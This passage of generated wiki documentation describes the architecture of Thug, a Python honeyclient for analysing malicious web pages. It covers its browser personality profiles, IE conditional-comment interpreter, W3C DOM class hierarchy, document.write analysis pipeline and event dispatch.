Each `.json` file in the personalities directory defines one browser/OS profile. The file's base name (without `.json`) becomes the personality key used with `--useragent` / `set_useragent()`.

| JSON field | Python accessor | Description |
|---|---|---|
| `userAgent` | `Personality.userAgent` | Full HTTP `User-Agent` string |
| `javaUserAgent` | `Personality.javaUserAgent` | Java plugin UA string |
| `version` | `Personality.browserVersion` | Browser version string (e.g., `"9.0"`) |
| `platform` | `Personality.platform` | Platform string (e.g., `"Win32"`) |
| `browserTag` | *(internal)* | Prefix used by `isIE()`, `isEdge()`, etc. |
| `cc_on` | `Personality.cc_on` | Dict of IE CC variables (e.g., `_jscript_version`) |
| `ScriptEngineMajorVersion` | `Personality.ScriptEngineMajorVersion()` | JScript major version integer |
| `ScriptEngineMinorVersion` | `Personality.ScriptEngineMinorVersion()` | JScript minor version integer |
| `ScriptEngineBuildVersion` | `Personality.ScriptEngineBuildVersion()` | JScript build version integer |
| `shellVariables` | `Personality.getShellVariable(name)` | Windows environment variable values |
| `specialFolders` | `Personality.getSpecialFolder(name)` | Windows special folder paths |

Both `shellVariables` and `specialFolders` keys are normalised to lowercase at load time so lookups are case-insensitive.

**Sources:** [thug/DOM/Personality.py:37-62]()

---

## The `Personality` Class

**File:** `thug/DOM/Personality.py`

`Personality` inherits from `dict`. On construction it walks `log.personalities_path`, loads every `.json` file, and keys each profile by its filename stem.

```
Personality(dict)
 ├── __init__()          — walks personalities dir, loads JSON files
 ├── userAgent           — property: reads current useragent key
 ├── javaUserAgent       — property
 ├── browserVersion      — property: Personality["version"]
 ├── platform            — property
 ├── browserMajorVersion — property: int(browserVersion.split(".")[0])
 ├── cc_on               — property: dict of IE CC variables
 ├── isIE()              — browserTag.startswith("ie")
 ├── isEdge()            — browserTag.startswith("edge")
 ├── isWindows()         — useragent string startswith("win")
 ├── isFirefox()         — browserTag.startswith("firefox")
 ├── isChrome()          — browserTag.startswith("chrome")
 ├── isSafari()          — browserTag.startswith("safari")
 ├── ScriptEngineMajorVersion()
 ├── ScriptEngineMinorVersion()
 ├── ScriptEngineBuildVersion()
 ├── getShellVariable(variableName)
 └── getSpecialFolder(folderName)
```

The active personality is selected at runtime via `log.ThugOpts.useragent`. Every accessor reads `self[log.ThugOpts.useragent]` to retrieve data for the current session.

**Diagram: Personality class and its consumers**

```mermaid
graph TD
    JSON["".json profile files\n(thug/conf/personalities/)"]
    P["Personality(dict)\nthug/DOM/Personality.py"]
    JSON -->|"loaded by __init__"| P

    P -->|"userAgent, platform"| NAV["Navigator\nthug/DOM/Navigator.py"]
    P -->|"isIE/isFirefox/isChrome/isSafari\nbrowserMajorVersion"| CONSOLE["Console\nthug/DOM/Console.py"]
    P -->|"isIE/isFirefox/isChrome/isSafari"| HIST["History\nthug/DOM/History.py"]
    P -->|"isIE/isChrome"| EXT["External\nthug/DOM/External.py"]
    P -->|"cc_on, platform"| CCI["CCInterpreter\nthug/DOM/CCInterpreter.py"]
    P -->|"isIE/isFirefox/isChrome/isSafari"| WIN["Window\nthug/DOM/Window.py"]
    P -->|"browserVersion"| JSENG["JSEngine\nthug/DOM/JSEngine.py"]
```

**Sources:** [thug/DOM/Personality.py:27-128](), [thug/DOM/Console.py:32-48](), [thug/DOM/History.py:36-49](), [thug/DOM/External.py:34-42](), [thug/DOM/CCInterpreter.py:39-54]()

---

## Available Personalities

The personality key used by `set_useragent()` follows the naming convention `<os><browser><version>`. The following personalities are referenced in the functional test suite:

| Key | Browser | OS | Notes |
|---|---|---|---|
| `winxpie60` | IE 6.0 | Windows XP | JScript 5.6 |
| `winxpie70` | IE 7.0 | Windows XP | JScript 5.7 |
| `win7ie90` | IE 9.0 | Windows 7 | JScript 9 |
| `win7ie100` | IE 10.0 | Windows 7 | JScript 10 |
| `win10ie110` | IE 11.0 | Windows 10 | JScript 11 |
| `win7chrome49` | Chrome 49 | Windows 7 | |
| `win7firefox3` | Firefox 3 | Windows 7 | |
| `linuxfirefox40` | Firefox 40 | Linux | |
| `osx10safari5` | Safari 5 | OS X 10 | |
| `ipadsafari9` | Safari 9 | iPad | |
| `osx11safari14` | Safari 14 | OS X 11 | |

The JScript version values shown are taken from the `cc_on._jscript_version` field of each profile and are exposed by `CCInterpreter`.

**Sources:** [tests/functional/test\_misc\_ie60.py:16-16](), [tests/functional/test\_misc\_ie70.py:16-16](), [tests/functional/test\_misc\_ie90.py:20-20](), [tests/functional/test\_misc\_ie100.py:16-16](), [tests/functional/test\_misc\_ie110.py:16-16](), [tests/functional/test\_misc\_chrome.py:17-17](), [tests/functional/test\_misc\_firefox.py:13-15](), [tests/functional/test\_misc\_safari.py:13-14]()

---

## Personality Check Methods

`isIE()`, `isEdge()`, `isWindows()`, `isFirefox()`, `isChrome()`, and `isSafari()` are the primary dispatch mechanism throughout the DOM layer. They are called during object initialisation to conditionally attach browser-specific properties and methods.

**Diagram: Personality check flow in a DOM object constructor**

```mermaid
flowchart TD
    INIT["DOMObject.__init__()"]
    INIT --> PERS["log.ThugOpts.Personality"]
    PERS --> CHK_IE{"isIE()"}
    CHK_IE -->|"True"| INIT_IE["__init_*_personality_IE()"]
    CHK_IE -->|"False"| CHK_FF{"isFirefox()"}
    CHK_FF -->|"True"| INIT_FF["__init_*_personality_Firefox()"]
    CHK_FF -->|"False"| CHK_CR{"isChrome()"}
    CHK_CR -->|"True"| INIT_CR["__init_*_personality_Chrome()"]
    CHK_CR -->|"False"| CHK_SF{"isSafari()"}
    CHK_SF -->|"True"| INIT_SF["__init_*_personality_Safari()"]
    CHK_SF -->|"False"| DONE["(no additional setup)"]

    INIT_IE --> VER["browserMajorVersion\ncheck for version gates"]
    INIT_FF --> VER
```

Within each browser branch, `browserMajorVersion` is used to conditionally attach features only available in certain versions. For example, `Console.__init_console_personality_IE()` attaches `group`/`time`/`trace` only when `browserMajorVersion > 10`.

**Sources:** [thug/DOM/Console.py:49-69](), [thug/DOM/History.py:35-66](), [thug/DOM/External.py:34-60](), [thug/DOM/Personality.py:88-104]()

---

## `JSClass` — Base for All DOM Objects

**File:** `thug/DOM/JSClass.py`

`JSClass` is the Python base class for every object that is exposed directly to JavaScript in the V8 context. It provides the getter/setter/watchpoint mechanism that makes Python objects behave like JS objects.

| Member | Role |
|---|---|
| `__properties__` | Dict of `(getter_fn, setter_fn)` tuples, keyed by property name |
| `__methods__` | Dict of callables, keyed by method name |
| `__watchpoints__` | Dict of watch handler callables |
| `__getattr__` | Dispatches to `__properties__` getters or `__methods__` entries |
| `__setattr__` | Dispatches to `__properties__` setters |
| `toString()` | Returns `"[object ClassName]"` |
| `toLocaleString()` | Calls `toString()` |
| `valueOf()` | Returns `self` |
| `hasOwnProperty(name)` | Calls `hasattr(self, name)` |
| `__defineGetter__` / `__defineSetter__` | Binds a property getter or setter |
| `__lookupGetter__` / `__lookupSetter__` | Retrieves bound getter or setter |
| `watch(prop, handler)` | Registers a watchpoint |
| `unwatch(prop)` | Removes a watchpoint |

Two companion classes are defined in the same file:

- **`JSClassConstructor`** — wraps a class and produces `"function ClassName() { [native code] }"` when converted to string. Returned when JS accesses `.constructor` on any `JSClass` instance.
- **`JSClassPrototype`** — wraps a class and exposes `.constructor` and `.name`. Returned when JS accesses `.prototype`.

Every DOM class (`Window`, `Navigator`, `History`, `Console`, `Screen`, `External`, `MimeType`, `Plugin`, etc.) inherits from `JSClass`.

**Sources:** [thug/DOM/JSClass.py:1-110]()

---

## `CCInterpreter` — IE Conditional Comments

**File:** `thug/DOM/CCInterpreter.py`

IE supports conditional comments in JavaScript using the syntax `/*@cc_on ... @*/`. The `CCInterpreter.run(script)` method transforms such scripts into plain JavaScript before they are passed to the V8 engine.

The transformation replaces IE CC tokens with personality-derived values:

| Token in script | Replacement value |
|---|---|
| `@_jscript_version` | `cc_on["_jscript_version"]` from active personality |
| `@_win32` | `"true"` if `platform == "Win32"` else `"false"` |
| `@_x86` | `"true"` |
| `@_win16`, `@_win64`, `@_alpha`, `@_mc680x0` | `"false"` |
| `/*@if` / `@if` | `"if"` |
| `@elif` | `"else if"` |
| `@else` | `"else"` |
| `/*@end` / `@end` | `""` |
| `@cc_on!@` | `"*/!/*"` |

This means that a page checking `/*@cc_on @if (@_jscript_version >= 9) @*/` will behave differently for `win7ie90` (JScript 9) than for `winxpie60` (JScript 5.6), matching the real-browser behaviour that malicious pages exploit.

`CCInterpreter` is used only when the active personality reports `cc_on` data; it is called from the script processing path inside the `Window` or `DFT` layers.

**Diagram: CCInterpreter data flow**

```mermaid
flowchart LR
    RAW["Raw script with\n/*@cc_on ... @*/ tokens"]
    PERS["Personality.cc_on\n{_jscript_version: N}"]
    CCI["CCInterpreter.run(script)\nthug/DOM/CCInterpreter.py"]
    OUT["Plain JavaScript\n(ready for V8)"]

    RAW --> CCI
    PERS --> CCI
    CCI --> OUT
```

**Sources:** [thug/DOM/CCInterpreter.py:24-65](), [thug/DOM/Personality.py:85-86]()

---

## Shell Variables and Special Folders

For Windows personalities, the JSON profile can include `shellVariables` and `specialFolders` blocks. These are accessed by the ActiveX emulation layer (e.g., `WScript.Shell` and `Scripting.FileSystemObject`) to return realistic Windows paths.

- `getShellVariable(variableName)` — strips surrounding `%` characters and does a case-insensitive lookup in `shellVariables`. For example, `%TEMP%` → some temp path string.
- `getSpecialFolder(folderName)` — does a case-insensitive lookup in `specialFolders`. For example, `"0"` → `C:\WINDOWS`, `"1"` → `C:\WINDOWS\system32`.

Both mappings are normalised to lowercase keys during `Personality.__init__` so that lookups are always case-insensitive regardless of the casing used in the JSON file.

**Sources:** [thug/DOM/Personality.py:48-63](), [thug/DOM/Personality.py:115-128]()

---

# Page: W3C DOM Implementation

# W3C DOM Implementation

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [tests/functional/test_brokenurl.py](tests/functional/test_brokenurl.py)
- [tests/functional/test_image_processing.py](tests/functional/test_image_processing.py)
- [tests/functional/test_mimehandler.py](tests/functional/test_mimehandler.py)
- [tests/functional/test_screenshot.py](tests/functional/test_screenshot.py)
- [tests/samples/misc/testInsertAdjacentHTML5.html](tests/samples/misc/testInsertAdjacentHTML5.html)
- [thug/DOM/MIMEHandler.py](thug/DOM/MIMEHandler.py)
- [thug/DOM/W3C/Core/Attr.py](thug/DOM/W3C/Core/Attr.py)
- [thug/DOM/W3C/Core/CharacterData.py](thug/DOM/W3C/Core/CharacterData.py)
- [thug/DOM/W3C/Core/Document.py](thug/DOM/W3C/Core/Document.py)
- [thug/DOM/W3C/Core/DocumentFragment.py](thug/DOM/W3C/Core/DocumentFragment.py)
- [thug/DOM/W3C/Core/DocumentType.py](thug/DOM/W3C/Core/DocumentType.py)
- [thug/DOM/W3C/Core/Element.py](thug/DOM/W3C/Core/Element.py)
- [thug/DOM/W3C/Core/EntityReference.py](thug/DOM/W3C/Core/EntityReference.py)
- [thug/DOM/W3C/Core/NamedNodeMap.py](thug/DOM/W3C/Core/NamedNodeMap.py)
- [thug/DOM/W3C/Core/Node.py](thug/DOM/W3C/Core/Node.py)
- [thug/DOM/W3C/Core/ProcessingInstruction.py](thug/DOM/W3C/Core/ProcessingInstruction.py)
- [thug/DOM/W3C/Events/EventTarget.py](thug/DOM/W3C/Events/EventTarget.py)
- [thug/DOM/W3C/HTML/Dataset.py](thug/DOM/W3C/HTML/Dataset.py)
- [thug/DOM/W3C/HTML/HTMLBodyElement.py](thug/DOM/W3C/HTML/HTMLBodyElement.py)
- [thug/DOM/W3C/HTML/HTMLDocument.py](thug/DOM/W3C/HTML/HTMLDocument.py)
- [thug/DOM/W3C/HTML/HTMLElement.py](thug/DOM/W3C/HTML/HTMLElement.py)

</details>



This page documents the W3C DOM class hierarchy implemented in Thug's `thug/DOM/W3C/` directory. It covers how DOM nodes, elements, documents, and events are modeled in Python, how they are wired to the browser personality system, and how `document.write` triggers downstream analysis. For information about browser personality profiles (userAgent, `isIE()`, `isChrome()`, etc.) see [Browser Personalities](#5.1). For MIME content dispatch that runs after DOM processing, see [MIME Content Handling](#5.3).

---

## Overview

Thug's DOM layer is a Python implementation of the W3C DOM specification (Levels 1–3). It backs the JavaScript global context (`Window`) so that malicious pages can call standard DOM APIs — `document.createElement`, `getElementById`, `addEventListener`, `document.write`, and so on — and have those calls routed through Python handlers that drive further analysis. Every class in the hierarchy applies browser-personality-specific behavior at construction time by consulting `log.ThugOpts.Personality`.

**Directory layout:**

```
thug/DOM/W3C/
├── Core/          # Node, Element, Document, Attr, NamedNodeMap, CharacterData, …
├── HTML/          # HTMLDocument, HTMLElement, HTMLBodyElement, …
├── Events/        # EventTarget, Event, DocumentEvent, …
├── Style/         # CSS inline style support
└── Views/         # DocumentView
```

Sources: [thug/DOM/W3C/Core/Node.py:1-20](), [thug/DOM/W3C/Core/Element.py:1-30](), [thug/DOM/W3C/HTML/HTMLDocument.py:1-45]()

---

## Class Hierarchy

**DOM class inheritance tree:**

```mermaid
graph TD
    JSClass["JSClass\n(thug/DOM/JSClass.py)"]
    EventTarget["EventTarget\n(Events/EventTarget.py)"]
    Node["Node\n(Core/Node.py)"]
    CharacterData["CharacterData\n(Core/CharacterData.py)"]
    Text["Text\n(Core/Text.py)"]
    Comment["Comment\n(Core/Comment.py)"]
    CDATASection["CDATASection\n(Core/CDATASection.py)"]
    Attr["Attr\n(Core/Attr.py)"]
    DocumentType["DocumentType\n(Core/DocumentType.py)"]
    DocumentFragment["DocumentFragment\n(Core/DocumentFragment.py)"]
    EntityReference["EntityReference\n(Core/EntityReference.py)"]
    ProcessingInstruction["ProcessingInstruction\n(Core/ProcessingInstruction.py)"]
    Document["Document\n(Core/Document.py)"]
    HTMLDocument["HTMLDocument\n(HTML/HTMLDocument.py)"]
    Element["Element\n(Core/Element.py)"]
    ElementCSSInlineStyle["ElementCSSInlineStyle\n(Style/CSS/...)"]
    HTMLElement["HTMLElement\n(HTML/HTMLElement.py)"]
    HTMLBodyElement["HTMLBodyElement\n(HTML/HTMLBodyElement.py)"]
    HTMLHtmlElement["HTMLHtmlElement\n(HTML/HTMLHtmlElement.py)"]
    DocumentEvent["DocumentEvent\n(Events/DocumentEvent.py)"]
    DocumentView["DocumentView\n(Views/DocumentView.py)"]

    JSClass --> Node
    EventTarget --> Node
    Node --> CharacterData
    CharacterData --> Text
    CharacterData --> Comment
    CharacterData --> CDATASection
    Node --> Attr
    Node --> DocumentType
    Node --> DocumentFragment
    Node --> EntityReference
    Node --> ProcessingInstruction
    Node --> Document
    DocumentEvent --> Document
    DocumentView --> Document
    Document --> HTMLDocument
    Node --> Element
    ElementCSSInlineStyle --> Element
    Element --> HTMLElement
    HTMLElement --> HTMLBodyElement
    HTMLElement --> HTMLHtmlElement
    HTMLElement --> HTMLOtherElements["HTMLAnchorElement\nHTMLScriptElement\nHTMLInputElement\n..."]
```

Sources: [thug/DOM/W3C/Core/Node.py:16-36](), [thug/DOM/W3C/Core/Element.py:25-30](), [thug/DOM/W3C/Core/Document.py:16-21](), [thug/DOM/W3C/HTML/HTMLDocument.py:20-42](), [thug/DOM/W3C/HTML/HTMLElement.py:17-27]()

---

## Node

`Node` ([thug/DOM/W3C/Core/Node.py]()) is the root of the tree. Every DOM object ultimately inherits from it.

### Construction and storage

Each `Node` stores two references:

| Attribute | Purpose |
|-----------|---------|
| `self._doc` | The BeautifulSoup document object for the current page |
| `self._tag` | The BeautifulSoup `Tag` or `NavigableString` backing this node |

Both are exposed as properties `doc` and `tag` [thug/DOM/W3C/Core/Node.py:80-94]().

### Node type constants

All twelve W3C node-type integer constants are declared on the class, delegated from `NodeType` [thug/DOM/W3C/Core/Node.py:17-29]():

| Constant | Value |
|----------|-------|
| `ELEMENT_NODE` | 1 |
| `ATTRIBUTE_NODE` | 2 |
| `TEXT_NODE` | 3 |
| `CDATA_SECTION_NODE` | 4 |
| `DOCUMENT_NODE` | 9 |
| `DOCUMENT_TYPE_NODE` | 10 |
| `DOCUMENT_FRAGMENT_NODE` | 11 |
| … | … |

### Tree traversal properties

| Property | Implementation |
|----------|---------------|
| `childNodes` | `NodeList` wrapping `self.tag.contents` |
| `firstChild` / `lastChild` | Wrap `tag.contents[0]` / `tag.contents[-1]` via `DOMImplementation.wrap` |
| `nextSibling` / `previousSibling` | Wrap `tag.next_sibling` / `tag.previous_sibling` |
| `parentNode` | Wrap `tag.parent` |
| `ownerDocument` | Returns `log.DFT.window.doc` |
| `attributes` | Returns a `NamedNodeMap` for the tag |

Sources: [thug/DOM/W3C/Core/Node.py:126-188]()

### Tree mutation methods

`insertBefore`, `replaceChild`, `removeChild`, and `appendChild` are all implemented on `Node`. Each:

1. Increments the corresponding features counter when `features_logging` is enabled.
2. Guards against operating on read-only node types (`DOCUMENT_TYPE_NODE`, `NOTATION_NODE`, `ENTITY_REFERENCE_NODE`, `ENTITY_NODE`).
3. Handles special cases for `TEXT_NODE`, `COMMENT_NODE`, and `DOCUMENT_FRAGMENT_NODE` separately.
4. Delegates to BeautifulSoup `insert`, `append`, `extract`, and `replace_with`.

Sources: [thug/DOM/W3C/Core/Node.py:221-402]()

### Personality branching

At construction, `__init_node_personality` checks the active personality and conditionally attaches methods:

- **IE ≥ 9, Firefox, Chrome, Safari**: attach `compareDocumentPosition` (`_compareDocumentPosition`).
- **IE (all versions)**: attach `applyElement` (`_applyElement`).

Sources: [thug/DOM/W3C/Core/Node.py:47-78]()

---

## Element

`Element` ([thug/DOM/W3C/Core/Element.py]()) extends `Node` and `ElementCSSInlineStyle`. It represents all tag-based nodes.

### Attribute access

| Method | Behavior |
|--------|----------|
| `getAttribute(name, flags)` | Returns `tag.attrs[name]`; in IE < 8 with `flags & 4`, normalizes to URL via `HTTPSession.normalize_url` |
| `setAttribute(name, value)` | Stores to `tag.attrs`; if name is `src` or `archive`, immediately fetches the URL via `_navigator.fetch` |
| `removeAttribute(name)` | Deletes from `tag.attrs` |
| `getAttributeNode(name)` | Returns an `Attr` instance |
| `setAttributeNode(attr)` | Writes `attr.value` into `tag.attrs` |
| `hasAttribute(name)` | Delegates to `tag.has_attr(name)` |

`setAttribute` has additional Firefox-specific handling for `style` and `type` attributes that filters updates through a compatibility table (`FF_STYLES`, `FF_INPUTS`) [thug/DOM/W3C/Core/Element.py:205-239]().

### Selector and class methods (personality-gated)

| Method | Available on |
|--------|-------------|
| `querySelectorAll` | IE > 7, Firefox, Chrome, Safari |
| `querySelector` | IE > 7, Firefox, Chrome, Safari |
| `getElementsByClassName` | IE > 8, Firefox, Chrome, Safari |
| `classList` | IE > 8, Firefox, Chrome, Safari |
| `matches` | Firefox > 33, Chrome > 33, Safari > 6 |
| `mozMatchesSelector` | Firefox |
| `webkitMatchesSelector` | Chrome, Safari > 4 |
| `msMatchesSelector` | IE > 8 |

Sources: [thug/DOM/W3C/Core/Element.py:34-93]()

---

## Document

`Document` ([thug/DOM/W3C/Core/Document.py]()) extends `Node`, `DocumentEvent`, and `DocumentView`. It represents the document node itself.

### Factory methods

| Method | Creates |
|--------|---------|
| `createElement(tagname)` | New HTML element via `DOMImplementation.createHTMLElement` |
| `createDocumentFragment()` | A `DocumentFragment` |
| `createTextNode(data)` | A `Text` node wrapping `bs4.NavigableString` |
| `createComment(data)` | A `Comment` node wrapping `bs4.Comment` |
| `createCDATASection(data)` | A `CDATASection` node wrapping `bs4.CData` |
| `createAttribute(name)` | An `Attr` node |
| `createEntityReference(name)` | An `EntityReference` node |

Sources: [thug/DOM/W3C/Core/Document.py:168-220]()

### Lookup methods

| Method | Behavior |
|--------|----------|
| `getElementById(elementId)` | In IE < 8, uses `_getElementById_IE67` which also searches `name` attributes; otherwise uses `doc.find(id=...)` |
| `getElementsByTagName(tagname)` | `doc.find_all(tagname.lower())`; `"*"` returns all elements |
| `getElementsByClassName` | `doc.find_all(class_=classname)`; available based on personality |
| `querySelectorAll` / `querySelector` | Uses BeautifulSoup CSS selector engine; personality-gated |

Sources: [thug/DOM/W3C/Core/Document.py:223-288]()

### Personality features

| Personality | Added attributes/methods |
|-------------|--------------------------|
| IE ≤ 8 | `charset`, `defaultCharset` |
| IE ≥ 9 | `characterSet`, `inputEncoding`, `querySelectorAll`, `querySelector` |
| IE ≥ 9, Firefox, Chrome, Safari | `getElementsByClassName` |
| IE > 10 | `__proto__ = None` |

Sources: [thug/DOM/W3C/Core/Document.py:23-85]()

---

## HTMLDocument

`HTMLDocument` ([thug/DOM/W3C/HTML/HTMLDocument.py]()) is the object exposed to JavaScript as `document`. It extends `Document` and adds the HTML-specific surface area.

### Key properties

| Property | Notes |
|----------|-------|
| `title` | Gets/sets the `<title>` tag content via BeautifulSoup |
| `referrer` | Returns `log.last_url` or the `_referer` passed at construction |
| `cookie` | Reads from `log.HTTPSession.cookies`; setter calls `log.HTTPSession.set_cookies` |
| `domain` | Readable and writable; initialized from `urlparse(win.url).hostname` |
| `URL` | Returns `self._win.url` |
| `readyState` | Initially `"loading"` |
| `compatMode` | Always returns `"CSS1Compat"` |
| `visibilityState` | Always `"visible"` |
| `hidden` | Always `False` |
| `documentElement` | Returns an `HTMLHtmlElement` wrapping the `<html>` tag |
| `head` | Returns an `HTMLHeadElement`, lazily created |
| `body` | Returns the `HTMLBodyElement` set at construction |

Sources: [thug/DOM/W3C/HTML/HTMLDocument.py:134-293]()

### documentMode computation

`documentMode` is an IE-only property that determines the rendering engine version [thug/DOM/W3C/HTML/HTMLDocument.py:329-368]():

1. For IE < 8: returns `7` if `compatMode == "CSS1Compat"`, else `5`.
2. For IE ≥ 8: calls `DFT.force_handle_meta_x_ua_compatible()` to process any `<meta http-equiv="X-UA-Compatible">` tag.
3. Walks `self.compatible` (`HTMLDocumentCompatibleInfoCollection`) looking for `IE` user-agent entries.
4. Accepts versions `edge`, `emulateieN`, and integer values `5, 7, 8, 9, 10`.
5. Falls back to `min(majorVersion, 10)` if no valid entry is found.

### Personality surface differences

| Personality | Extra attributes |
|-------------|-----------------|
| IE < 8 | `compatible = None`; adds `all`, `createStyleSheet` |
| IE ≥ 8 | `compatible = HTMLDocumentCompatibleInfoCollection` |
| IE ≥ 8 | `implementation.createHTMLDocument` enabled |
| IE < 11 | `all`, `createStyleSheet` present |
| IE | `msHidden`, `msVisibilityState` |
| Firefox | `mozHidden`, `mozVisibilityState` |
| Chrome | `all`, `webkitHidden`, `webkitVisibilityState` |
| Safari | `all` |

Sources: [thug/DOM/W3C/HTML/HTMLDocument.py:43-98]()

---

## document.write Processing Pipeline

`document.write` is one of the most critical code paths — malicious pages routinely use it to inject scripts or markup that must be analyzed.

**document.write flow:**

```mermaid
flowchart TD
    A["document.write(html)"]
    B["Increment write count\n(features_logging)"]
    C["HTMLClassifier.classify(url, html)"]
    D["Append html to self._html list"]
    E{"Loop detected?\n(_html.count > 20)"}
    F["Log warning, return"]
    G["Parse with HTMLInspector\n(html.parser)"]
    H["For each tag in parsed content"]
    I{"Is bs4.Tag?"}
    J["parent.append(tag)"]
    K["Lookup DFT handler\nhandle_{tagname}"]
    L["Call handler(tag)"]
    M["HTMLClassifier.classify(url, str(self.tag))"]
    N["Second pass: re-parse and re-dispatch\n(skip script tags)"]

    A --> B
    B --> C
    C --> D
    D --> E
    E -->|"Yes"| F
    E -->|"No"| G
    G --> H
    H --> I
    I -->|"Yes"| J
    J --> K
    K --> L
    L --> M
    M --> N
```

Sources: [thug/DOM/W3C/HTML/HTMLDocument.py:383-469]()

Key behaviors:
- `write(html)` accumulates content in `self._html` and appends parsed nodes to the live `doc` tree.
- Each new tag is immediately dispatched to the matching `DFT.handle_<tagname>` handler (e.g., `handle_script`, `handle_iframe`).
- A duplicate-write guard limits the same string to 20 occurrences before issuing a loop warning.
- `writeln(text)` is a thin wrapper that appends `"\n"`.
- `open()` resets `self.doc` to an empty BeautifulSoup document.
- `close()` joins `self._html`, runs `HTMLInspector.run`, and replaces `self.doc`.

---

## EventTarget

`EventTarget` ([thug/DOM/W3C/Events/EventTarget.py]()) is a mixin that all `Node` subclasses inherit through the `Node(JSClass, EventTarget)` declaration. It implements the DOM event model.

### Event listener registration

```mermaid
flowchart LR
    subgraph Standard["W3C Standard (IE8+, Firefox, Chrome, Safari)"]
        AEL["addEventListener(eventType, listener, capture)"]
        REL["removeEventListener(eventType, listener, capture)"]
    end
    subgraph Proprietary["IE Proprietary (IE < 11)"]
        ATE["attachEvent(eventType, handler)"]
        DTE["detachEvent(eventType, handler)"]
    end
    AEL --> Insert["__insert_listener\n(tag._listeners list)"]
    ATE --> Strip["Strip 'on' prefix"] --> AEL
    REL --> Remove["tag._listeners.remove(...)"]
    DTE --> Strip2["Strip 'on' prefix"] --> REL
```

Listeners are stored as `(eventType, listener, capture)` tuples in `tag._listeners`. Handlers registered via attribute/property assignment have `prio=True` and are inserted at index 0; those from `addEventListener` are appended [thug/DOM/W3C/Events/EventTarget.py:68-90]().

IE < 9 with `attachEvent` permits duplicate registrations; all other browsers silently deduplicate.

### Event dispatch

`dispatchEvent(evtObject)` implements the full W3C event propagation model [thug/DOM/W3C/Events/EventTarget.py:225-258]():

1. **Capture phase** — walks up the ancestor chain via `_dispatchCaptureEvent`, invoking capture listeners.
2. **AT_TARGET** — invokes both capture and bubbling listeners on the target element.
3. **Bubbling phase** — walks up via `_dispatchBubblingEvent`, invoking bubbling listeners.

`_do_dispatch` sets `window.event = evtObject` and invokes the listener. For IE < 9, it calls `listener()` directly; for all others, it calls `listener.apply(evtObject.currentTarget)`.

Sources: [thug/DOM/W3C/Events/EventTarget.py:169-258]()

---

## Supporting Node Classes

### Attr

`Attr` ([thug/DOM/W3C/Core/Attr.py]()) represents a single element attribute.

| Property/Method | Notes |
|-----------------|-------|
| `name` | The attribute key string |
| `value` | Reads from / writes to `parent.tag[attr]` |
| `specified` | `True` if the attribute actually exists on the owner element |
| `ownerElement` | Returns the parent `Element` if `nodeType == ELEMENT_NODE` |
| `nodeType` | `ATTRIBUTE_NODE` |

Sources: [thug/DOM/W3C/Core/Attr.py:36-101]()

### NamedNodeMap

`NamedNodeMap` ([thug/DOM/W3C/Core/NamedNodeMap.py]()) provides indexed and named access to an element's attribute set. It wraps `tag.attrs` directly.

| Method | Behavior |
|--------|----------|
| `getNamedItem(name)` | Returns an `Attr` or `None` |
| `setNamedItem(attr)` | Writes to `tag.attrs`, returns old `Attr` if replaced |
| `removeNamedItem(name)` | Deletes from `tag.attrs` |
| `item(index)` | Index-based access using `list(tag.attrs)` ordering |
| `length` | `len(tag.attrs)` |

`__getattr__` delegates to `getNamedItem`, enabling `map.href`-style access [thug/DOM/W3C/Core/NamedNodeMap.py:14-15]().

### CharacterData

`CharacterData` ([thug/DOM/W3C/Core/CharacterData.py]()) is the base for `Text`, `Comment`, and `CDATASection`. It exposes `data`, `length`, `substringData`, `appendData`, `insertData`, `deleteData`, and `replaceData`.

### DocumentType

`DocumentType` ([thug/DOM/W3C/Core/DocumentType.py]()) wraps the BeautifulSoup `Doctype` object. It parses the doctype name with a regex. For IE 9 specifically, it adds `entities` and `notations` as `NamedNodeMap` instances [thug/DOM/W3C/Core/DocumentType.py:23-26]().

### DocumentFragment

`DocumentFragment` ([thug/DOM/W3C/Core/DocumentFragment.py]()) creates a synthetic `<documentfragment>` BeautifulSoup tag as its backing store. `querySelectorAll` and `querySelector` are conditionally attached based on personality — IE > 7, or always for Firefox/Chrome/Safari.

---

## HTMLElement

`HTMLElement` ([thug/DOM/W3C/HTML/HTMLElement.py]()) extends `Element` and adds the HTML-specific API surface.

### innerHTML and outerHTML

`innerHTML` is a read/write property [thug/DOM/W3C/HTML/HTMLElement.py:72-105]():

- **getter**: serializes `tag.contents` to a string via `io.StringIO`.
- **setter**: clears the tag, parses the new HTML with BeautifulSoup, appends each node, and dispatches each named tag to `log.DFT.handle_<name>`. Also runs `HTMLClassifier.classify` on the new content.

`outerHTML` shares the same setter but its getter returns `str(self.tag)`.

### dataset

The `Dataset` helper class ([thug/DOM/W3C/HTML/Dataset.py]()) wraps `tag.attrs` and maps camelCase access to `data-*` HTML attributes using a regex substitution. It is attached as `self.dataset` on elements when the browser version supports it [thug/DOM/W3C/HTML/HTMLElement.py:46-60]().

| Personality | dataset available from version |
|-------------|-------------------------------|
| IE | > 10 |
| Firefox | > 5 |
| Chrome | > 7 |
| Safari | > 4 |

### insertAdjacentHTML

`insertAdjacentHTML(position, text)` supports the four standard positions (`beforebegin`, `afterbegin`, `beforeend`, `afterend`) and raises `DOMException.NOT_SUPPORTED_ERR` for any other value [thug/DOM/W3C/HTML/HTMLElement.py:135-159]().

### Layout properties

Several visual layout properties return plausible but randomized values to satisfy scripts that query element geometry:

| Property | Returns |
|----------|---------|
| `clientWidth` | `800` |
| `clientHeight` | `600` |
| `offsetTop` | `random.randint(1, 10)` |
| `offsetLeft` | `random.randint(10, 100)` |
| `offsetWidth` | `random.randint(10, 100)` |
| `offsetHeight` | `random.randint(10, 100)` |
| `scrollTop` | `random.randint(0, 100)` |
| `scrollHeight` | `random.randint(10, 100)` |

Sources: [thug/DOM/W3C/Core/Element.py:146-160](), [thug/DOM/W3C/HTML/HTMLElement.py:119-133]()

---

## Relationship Between DOM Classes and the Analysis Engine

This diagram shows how the DOM layer connects to the rest of the analysis engine, tracing the code entities involved.

```mermaid
flowchart TD
    Win["Window\n(DOM/Window.py)"]
    Doc["HTMLDocument\n(HTML/HTMLDocument.py)"]
    DFT["DFT\n(DOM/DFT.py)"]
    DOMImpl["DOMImplementation\n(log.DOMImplementation)"]
    HTMLI["HTMLInspector\n(log.HTMLInspector)"]
    HTMLCls["HTMLClassifier\n(log.HTMLClassifier)"]
    JSEng["JSEngine\n(DOM/JSEngine.py)"]
    HTTPSess["HTTPSession\n(DOM/HTTPSession.py)"]

    Win -->|"win.doc"| Doc
    Win -->|"delegates DOM traversal to"| DFT
    Doc -->|"write() calls DFT.handle_X(tag)"| DFT
    Doc -->|"createElement via"| DOMImpl
